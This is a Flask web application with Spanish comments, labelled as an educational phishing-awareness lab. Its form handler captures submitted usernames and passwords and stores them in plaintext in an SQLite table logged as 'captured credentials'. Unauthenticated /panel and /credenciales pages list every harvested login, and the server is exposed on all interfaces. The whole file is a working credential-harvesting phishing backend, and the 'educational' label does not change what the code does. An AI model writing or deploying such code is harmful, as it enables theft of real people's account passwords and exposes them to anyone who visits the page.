from flask import Flask, render_template, request
from datetime import datetime
import sqlite3

app = Flask(__name__)


# CONEXIÓN A LA BASE DE DATOS
def conectar_db():
    return sqlite3.connect("laboratorio.db")


# CREAR BASE DE DATOS
def crear_base_datos():
    conexion = conectar_db()

    # Tabla de eventos (la que ya tenías)
    conexion.execute("""
        CREATE TABLE IF NOT EXISTS eventos (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            tipo TEXT NOT NULL,
            fecha TEXT NOT NULL
        )
    """)

    # Tabla nueva para guardar credenciales
    conexion.execute("""
        CREATE TABLE IF NOT EXISTS credenciales (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            usuario TEXT NOT NULL,
            contrasena TEXT NOT NULL,
            fecha TEXT NOT NULL
        )
    """)

    conexion.commit()
    conexion.close()


# REGISTRAR EVENTOS
def registrar_evento(tipo):
    conexion = conectar_db()

    fecha = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    conexion.execute(
        "INSERT INTO eventos (tipo, fecha) VALUES (?, ?)",
        (tipo, fecha)
    )

    conexion.commit()
    conexion.close()


# GUARDAR CREDENCIALES
def guardar_credenciales(usuario, contrasena):
    conexion = conectar_db()
    fecha = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    conexion.execute(
        "INSERT INTO credenciales (usuario, contrasena, fecha) VALUES (?, ?, ?)",
        (usuario, contrasena, fecha)
    )
    
    conexion.commit()
    conexion.close()
    
    # También lo registramos como evento
    registrar_evento(f"Credenciales capturadas: {usuario}")


# PÁGINA PRINCIPAL
@app.route("/")
def inicio():
    return render_template("index.html")


# FEED EDUCATIVO
@app.route("/inicio")
def pagina_inicio():
    return render_template("inicio.html")


# SIMULACIÓN EDUCATIVA — AHORA CAPTURA Y GUARDA LOS DATOS
@app.route("/simular", methods=["POST"])
def simular():
    # Obtener los datos del formulario
    usuario = request.form.get("usuario", "")
    contrasena = request.form.get("contrasena", "")
    
    # Guardar en la base de datos
    guardar_credenciales(usuario, contrasena)
    registrar_evento("Simulación educativa iniciada")
    
    # Llevar al feed como ya hacía antes
    return render_template("resultado.html")


# PANEL DE EVENTOS — AHORA TAMBIÉN MUESTRA LAS CREDENCIALES
@app.route("/panel")
def panel():
    conexion = conectar_db()

    eventos = conexion.execute(
        "SELECT * FROM eventos ORDER BY id DESC"
    ).fetchall()
    
    credenciales = conexion.execute(
        "SELECT * FROM credenciales ORDER BY id DESC"
    ).fetchall()

    conexion.close()

    return render_template("panel.html", eventos=eventos, credenciales=credenciales)


# RUTA PARA VER SOLO LAS CREDENCIALES GUARDADAS
@app.route("/credenciales")
def ver_credenciales():
    conexion = conectar_db()
    credenciales = conexion.execute(
        "SELECT * FROM credenciales ORDER BY id DESC"
    ).fetchall()
    conexion.close()
    
    return f"""
    <html>
    <head>
        <meta charset='utf-8'>
        <title>Credenciales Recopiladas</title>
        <style>
            body {{ font-family: Arial; padding: 30px; background: #f5f5f5; }}
            h1 {{ text-align: center; color: #262626; }}
            table {{ border-collapse: collapse; width: 100%; max-width: 700px; margin: 20px auto; background: white; }}
            th, td {{ padding: 12px; text-align: left; border-bottom: 1px solid #ddd; }}
            th {{ background: #0095f6; color: white; }}
        </style>
    </head>
    <body>
        <h1>📋 Credenciales Recopiladas</h1>
        <table>
            <tr><th>ID</th><th>Usuario / Correo</th><th>Contraseña</th><th>Fecha y Hora</th></tr>
            {"".join(f"<tr><td>{c[0]}</td><td>{c[1]}</td><td>{c[2]}</td><td>{c[3]}</td></tr>" for c in credenciales) if credenciales else "<tr><td colspan='4' style='text-align:center'>No hay datos todavía</td></tr>"}
        </table>
        <p style='text-align:center; margin-top:20px; color:#888; font-size:12px;'>Laboratorio educativo de concientización sobre phishing</p>
    </body>
    </html>
    """


# INICIAR APLICACIÓN
if __name__ == "__main__":
    crear_base_datos()  # Crea las tablas si no existen
    app.run(
        host="0.0.0.0",
        port=5000,
        debug=False
    )
    